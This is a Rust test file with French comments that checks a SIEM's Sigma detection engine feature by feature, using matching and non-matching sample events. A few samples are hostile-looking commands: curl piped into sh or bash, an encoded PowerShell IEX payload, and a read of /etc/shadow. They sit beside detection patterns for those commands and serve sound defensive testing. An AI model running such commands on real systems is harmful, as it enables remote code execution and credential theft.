//! Matrice des fonctionnalités Sigma : chaque TYPE de détection (modificateur,
//! forme de condition, type de champ) est testé isolément, avec au moins un
//! événement qui doit déclencher et un qui ne doit pas.
//!
//! Les règles du dépôt n'utilisent qu'une partie de Sigma : cette matrice garantit
//! que le moteur gère aussi le reste, pour la prochaine règle qu'on écrira (ou
//! qu'on importera de SigmaHQ). Une mise à jour de rsigma qui casserait un
//! modificateur fait échouer `cargo test` ici, avant la production.

use serde_json::{Value, json};
use siem_sigma::{Detector, DetectorConfig};
use std::path::{Path, PathBuf};

struct Case {
    name: &'static str,
    /// Bloc `detection:` de la règle (YAML)
    detection: &'static str,
    matches: Vec<Value>,
    no_match: Vec<Value>,
}

fn ev(fields: Value) -> Value {
    let mut e = json!({"event": {"module": "matrix"}});
    for (k, v) in fields.as_object().unwrap() {
        e[k] = v.clone();
    }
    e
}

fn cases() -> Vec<Case> {
    vec![
        Case {
            name: "valeur exacte, insensible à la casse",
            detection: "sel:\n    user.name: Administrator\n  condition: sel",
            matches: vec![ev(json!({"user": {"name": "administrator"}}))],
            no_match: vec![ev(json!({"user": {"name": "administrator2"}}))],
        },
        Case {
            name: "liste de valeurs = OU",
            detection: "sel:\n    user.name: [alice, bob]\n  condition: sel",
            matches: vec![ev(json!({"user": {"name": "bob"}}))],
            no_match: vec![ev(json!({"user": {"name": "carol"}}))],
        },
        Case {
            name: "plusieurs champs = ET",
            detection: "sel:\n    user.name: alice\n    event.outcome: failure\n  condition: sel",
            matches: vec![ev(
                json!({"user": {"name": "alice"}, "event": {"module": "matrix", "outcome": "failure"}}),
            )],
            no_match: vec![ev(
                json!({"user": {"name": "alice"}, "event": {"module": "matrix", "outcome": "success"}}),
            )],
        },
        Case {
            name: "joker *",
            detection: "sel:\n    process.executable: '*\\powershell.exe'\n  condition: sel",
            matches: vec![ev(
                json!({"process": {"executable": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"}}),
            )],
            no_match: vec![ev(
                json!({"process": {"executable": "C:\\Windows\\System32\\cmd.exe"}}),
            )],
        },
        Case {
            name: "|contains",
            detection: "sel:\n    process.command_line|contains: ' -enc '\n  condition: sel",
            matches: vec![ev(
                json!({"process": {"command_line": "powershell -nop -enc SQBFAFgA"}}),
            )],
            no_match: vec![ev(
                json!({"process": {"command_line": "powershell -File a.ps1"}}),
            )],
        },
        Case {
            name: "|startswith",
            detection: "sel:\n    url.path|startswith: /admin\n  condition: sel",
            matches: vec![ev(json!({"url": {"path": "/admin/login"}}))],
            no_match: vec![ev(json!({"url": {"path": "/public/admin"}}))],
        },
        Case {
            name: "|endswith",
            detection: "sel:\n    file.path|endswith: /shadow\n  condition: sel",
            matches: vec![ev(json!({"file": {"path": "/etc/shadow"}}))],
            no_match: vec![ev(json!({"file": {"path": "/etc/shadow-"}}))],
        },
        Case {
            name: "|contains|all",
            detection: "sel:\n    process.command_line|contains|all: [curl, '| sh']\n  condition: sel",
            matches: vec![ev(
                json!({"process": {"command_line": "curl -s http://x | sh"}}),
            )],
            no_match: vec![ev(
                json!({"process": {"command_line": "curl -s http://x -o a.sh"}}),
            )],
        },
        Case {
            name: "|re (expression régulière)",
            detection: "sel:\n    user.name|re: '^svc-[a-z]+[0-9]$'\n  condition: sel",
            matches: vec![ev(json!({"user": {"name": "svc-backup2"}}))],
            no_match: vec![ev(json!({"user": {"name": "svc-backup"}}))],
        },
        Case {
            name: "|cidr",
            detection: "sel:\n    source.ip|cidr: 203.0.113.0/24\n  condition: sel",
            matches: vec![ev(json!({"source": {"ip": "203.0.113.77"}}))],
            no_match: vec![ev(json!({"source": {"ip": "198.51.100.23"}}))],
        },
        Case {
            name: "|base64offset|contains (commande PowerShell encodée)",
            detection: "sel:\n    process.command_line|base64offset|contains: 'IEX'\n  condition: sel",
            // "IEX(New..." en base64 (les 3 décalages sont générés par le modificateur)
            matches: vec![ev(
                json!({"process": {"command_line": "powershell -enc SUVYKE5ldy1PYmplY3Q="}}),
            )],
            no_match: vec![ev(
                json!({"process": {"command_line": "powershell -enc R2V0LURhdGU="}}),
            )],
        },
        Case {
            name: "|gt numérique",
            detection: "sel:\n    destination.port|gt: 1024\n  condition: sel",
            matches: vec![ev(json!({"destination": {"port": 4444}}))],
            no_match: vec![ev(json!({"destination": {"port": 443}}))],
        },
        Case {
            name: "champ tableau ECS : correspond s'il CONTIENT la valeur",
            detection: "sel:\n    event.category: authentication\n  condition: sel",
            matches: vec![ev(
                json!({"event": {"module": "matrix", "category": ["authentication", "session"]}}),
            )],
            no_match: vec![ev(
                json!({"event": {"module": "matrix", "category": ["network"]}}),
            )],
        },
        Case {
            name: "valeur null = champ absent",
            detection: "sel:\n    user.name: alice\n  no_tty:\n    process.tty: null\n  condition: sel and no_tty",
            matches: vec![ev(json!({"user": {"name": "alice"}}))],
            no_match: vec![ev(
                json!({"user": {"name": "alice"}, "process": {"tty": "pts/0"}}),
            )],
        },
        Case {
            name: "condition « and not » (filtre de faux positifs)",
            detection: "sel:\n    event.action: user-created\n  filter:\n    user.name|endswith: '$'\n  condition: sel and not filter",
            matches: vec![ev(
                json!({"event": {"module": "matrix", "action": "user-created"}, "user": {"name": "backdoor"}}),
            )],
            no_match: vec![ev(
                json!({"event": {"module": "matrix", "action": "user-created"}, "user": {"name": "WS01$"}}),
            )],
        },
        Case {
            name: "condition « 1 of selection_* »",
            detection: "selection_a:\n    user.name: alice\n  selection_b:\n    user.name: bob\n  condition: 1 of selection_*",
            matches: vec![ev(json!({"user": {"name": "bob"}}))],
            no_match: vec![ev(json!({"user": {"name": "carol"}}))],
        },
        Case {
            name: "condition « all of selection_* »",
            detection: "selection_dl:\n    process.command_line|contains: curl\n  selection_pipe:\n    process.command_line|contains: '| bash'\n  condition: all of selection_*",
            matches: vec![ev(
                json!({"process": {"command_line": "curl http://x | bash"}}),
            )],
            no_match: vec![ev(json!({"process": {"command_line": "curl http://x"}}))],
        },
        Case {
            name: "parenthèses et priorité des opérateurs",
            detection: "a:\n    user.name: alice\n  b:\n    user.name: bob\n  c:\n    event.outcome: success\n  condition: (a or b) and not c",
            matches: vec![ev(
                json!({"user": {"name": "bob"}, "event": {"module": "matrix", "outcome": "failure"}}),
            )],
            no_match: vec![
                ev(
                    json!({"user": {"name": "bob"}, "event": {"module": "matrix", "outcome": "success"}}),
                ),
                ev(
                    json!({"user": {"name": "carol"}, "event": {"module": "matrix", "outcome": "failure"}}),
                ),
            ],
        },
        Case {
            name: "logsource : une règle ne voit que SES événements",
            detection: "sel:\n    user.name: alice\n  condition: sel",
            matches: vec![ev(json!({"user": {"name": "alice"}}))],
            // même champ, mais l'événement n'a pas le logsource de la règle
            no_match: vec![json!({"event": {"module": "autre"}, "user": {"name": "alice"}})],
        },
    ]
}

fn workdir() -> PathBuf {
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join("sigma_features");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("rules")).unwrap();
    dir
}

#[test]
fn every_sigma_feature_matches_and_only_matches_what_it_should() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../..")
        .canonicalize()
        .unwrap();
    let dir = workdir();
    std::fs::write(
        dir.join("logsources.yml"),
        "logsources:\n  - when: { event.module: matrix }\n    set: { product: lab_matrix }\n",
    )
    .unwrap();
    let cases = cases();
    for (i, c) in cases.iter().enumerate() {
        let rule = format!(
            "title: '{title}'\nid: 00000000-0000-4000-8000-{i:012}\nstatus: test\nlevel: medium\nlogsource:\n  product: lab_matrix\ndetection:\n  {det}\n",
            title = c.name.replace('\'', "''"),
            det = c.detection
        );
        std::fs::write(dir.join("rules").join(format!("case_{i:02}.yml")), rule).unwrap();
    }
    let det = Detector::load(&DetectorConfig {
        rules_dir: dir.join("rules"),
        pipeline_file: root.join("rules/mappings/ecs.yml"),
        logsources_file: dir.join("logsources.yml"),
    })
    .expect("chargement de la matrice");
    assert_eq!(
        det.rule_count(),
        cases.len(),
        "une règle de la matrice n'a pas été chargée"
    );

    let mut failures = vec![];
    for (i, c) in cases.iter().enumerate() {
        let id = format!("00000000-0000-4000-8000-{i:012}");
        let fired = |e: &Value| det.detect(e).iter().any(|m| m.rule_id == id);
        assert!(
            !c.matches.is_empty() && !c.no_match.is_empty(),
            "{} : il faut des cas des deux sortes",
            c.name
        );
        for e in &c.matches {
            if !fired(e) {
                failures.push(format!("{} : devait déclencher sur {e}", c.name));
            }
        }
        for e in &c.no_match {
            if fired(e) {
                failures.push(format!("{} : ne devait PAS déclencher sur {e}", c.name));
            }
        }
    }
    assert!(
        failures.is_empty(),
        "matrice Sigma :\n{}",
        failures.join("\n")
    );
    eprintln!("{} fonctionnalités Sigma vérifiées", cases.len());
}

/// Lot 9 : une règle « deprecated » ou « unsupported » n'est pas chargée ; une
/// règle « experimental », « test » ou « stable » l'est.
#[test]
fn retired_rules_are_not_loaded() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../..")
        .canonicalize()
        .unwrap();
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join("sigma_status");
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("rules")).unwrap();
    std::fs::write(
        dir.join("logsources.yml"),
        "logsources:\n  - when: { event.module: matrix }\n    set: { product: lab_matrix }\n",
    )
    .unwrap();
    for (i, status) in [
        "stable",
        "test",
        "experimental",
        "deprecated",
        "unsupported",
    ]
    .iter()
    .enumerate()
    {
        std::fs::write(
            dir.join("rules").join(format!("r{i}.yml")),
            format!("title: r{i}\nid: 00000000-0000-4000-9000-{i:012}\nstatus: {status}\nlevel: low\nlogsource:\n  product: lab_matrix\ndetection:\n  sel:\n    user.name: x\n  condition: sel\n"),
        )
        .unwrap();
    }
    let det = Detector::load(&DetectorConfig {
        rules_dir: dir.join("rules"),
        pipeline_file: root.join("rules/mappings/ecs.yml"),
        logsources_file: dir.join("logsources.yml"),
    })
    .unwrap();
    assert_eq!(det.rule_count(), 3);
    let fired = det.detect(&ev(json!({"user": {"name": "x"}})));
    assert_eq!(fired.len(), 3);
}
